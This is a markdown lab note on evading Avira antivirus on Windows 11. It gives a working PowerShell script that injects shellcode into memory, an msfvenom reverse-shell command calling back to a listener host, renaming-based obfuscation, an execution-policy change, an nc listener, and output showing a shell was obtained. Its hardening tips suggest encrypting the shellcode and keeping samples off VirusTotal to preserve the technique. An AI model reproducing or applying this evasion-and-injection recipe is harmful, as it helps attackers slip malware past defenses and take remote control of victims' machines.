## Traditional Way

**# 🧬 PowerShell In-Memory Injection & AV Evasion (Avira Bypass)

This note documents a successful antivirus evasion technique using PowerShell to inject a shellcode payload directly into memory, avoiding disk detection. Tested against **Avira** on **Windows 11**, using x86 **PowerShell interpreter** and **msfvenom payload**.

---

## 🪲 Problem

> AV (Avira) detected and quarantined the `.exe` file due to signature-based detection.

---

## 🎯 Goal

Inject shellcode into memory using **PowerShell**, bypassing AV detection **without writing to disk**.

---

## 🛠️ Original In-Memory Injection Script (Basic)

```powershell
$code = '
[DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(...);
[DllImport("kernel32.dll")] public static extern IntPtr CreateThread(...);
[DllImport("msvcrt.dll")] public static extern IntPtr memset(...);';

$winFunc = Add-Type -memberDefinition $code -Name "Win32" -namespace Win32Functions -passthru;

[Byte[]] $sc = <your_shellcode_here>;

$size = 0x1000;
if ($sc.Length -gt 0x1000) { $size = $sc.Length }

$x = $winFunc::VirtualAlloc(0,$size,0x3000,0x40);
for ($i=0; $i -le ($sc.Length-1); $i++) {
  $winFunc::memset([IntPtr]($x.ToInt32()+$i), $sc[$i], 1)
}
$winFunc::CreateThread(0,0,$x,0,0,0); for (;;) { Start-sleep 60 }
```

---

## 🧪 Shellcode Generation (x86 reverse shell)

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.50.1 LPORT=443 -f powershell -v sc
```

Output gets pasted into `$sc = ...` in the script above.

---

## 🚫 AV Detection

- **Detected by 28/59** AVs on VirusTotal
- Avira flags and quarantines the script on Windows 11

---

## 🔄 Evasion via Obfuscation

> **Renamed key variables/functions** to avoid string signature detection.

### Changes:
| Old Name  | New Name  |
|-----------|-----------|
| `$sc`     | `$var1`   |
| `$winFunc`| `$var2`   |
| `Win32`   | `iWin32`  |

### Updated Evasion Script Snippet
```powershell
$var2 = Add-Type -memberDefinition $code -Name "iWin32" -namespace Win32Functions -passthru;
[Byte[]] $var1 = <obfuscated_shellcode_here>;

$size = 0x1000;
if ($var1.Length -gt 0x1000) { $size = $var1.Length }

$x = $var2::VirtualAlloc(0,$size,0x3000,0x40);
for ($i=0; $i -le ($var1.Length-1); $i++) {
  $var2::memset([IntPtr]($x.ToInt32()+$i), $var1[$i], 1)
}
$var2::CreateThread(0,0,$x,0,0,0); for (;;) { Start-sleep 60 }
```

---

## ⚙️ Execution Setup (on Target)

1. **Use x86 PowerShell** (`powershell (x86)` launcher)
2. **Change Execution Policy**:
```powershell
PS C:\Users\offsec\Desktop> Get-ExecutionPolicy -Scope CurrentUser
Undefined

PS C:\Users\offsec\Desktop> Set-ExecutionPolicy -ExecutionPolicy Unrestricted -Scope CurrentUser

Execution Policy Change
The execution policy helps protect you from scripts that you do not trust. Changing the execution policy might expose
you to the security risks described in the about_Execution_Policies help Module at
https:/go.microsoft.com/fwlink/?LinkID=135170. Do you want to change the execution policy?
[Y] Yes  [A] Yes to All  [N] No  [L] No to All  [S] Suspend  [?] Help (default is "N"): A

PS C:\Users\offsec\Desktop> Get-ExecutionPolicy -Scope CurrentUser
Unrestricted
```
1. **Run Listener on Kali**:
```bash
nc -lvnp 443
```
4. **Execute Script**:
```powershell
.\bypass.ps1
```

---

## ✅ Result

- Avira **did not detect** the modified PowerShell script.
- Reverse shell successfully established:
```
connect to [192.168.50.1] from (UNKNOWN) [192.168.50.62]
C:\Users\offsec> whoami
client01\offsec
```

---

## 🛡️ Notes on Hardening Bypass

- **Randomize names** and logic structure further if detection persists.
- Consider **AES encryption of shellcode** with a runtime decryption loop.
- Be aware: Advanced EDR can still catch this via behavior + ML detection.
- **Do NOT upload obfuscated samples to VirusTotal** – could burn your technique.

---

## 📚 References

- [Microsoft Docs - Execution Policies](https://go.microsoft.com/fwlink/?LinkID=135170)
- [PowerShell Add-Type Cmdlet](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/add-type)

**

